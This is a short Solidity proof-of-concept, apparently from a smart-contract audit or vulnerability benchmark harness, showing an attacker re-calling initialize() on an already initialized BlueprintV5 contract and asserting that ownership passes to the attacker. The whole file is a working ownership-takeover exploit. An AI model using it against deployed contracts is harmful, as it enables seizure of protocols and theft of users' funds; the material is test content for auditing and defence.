// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_199_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        _attacker(attacker);
        _protocol(address(blueprint));

        // BlueprintV5 was deployed directly with `new` in setUp (not behind a UUPS/ERC1967 proxy),
        // and initialize() was already called once. Attempt to re-initialize from an attacker.
        vm.prank(attacker);
        blueprint.initialize();

        // Harmful outcome: attacker claims ownership.
        assertEq(blueprint.owner(), attacker, "attacker did not claim ownership");
    }
}
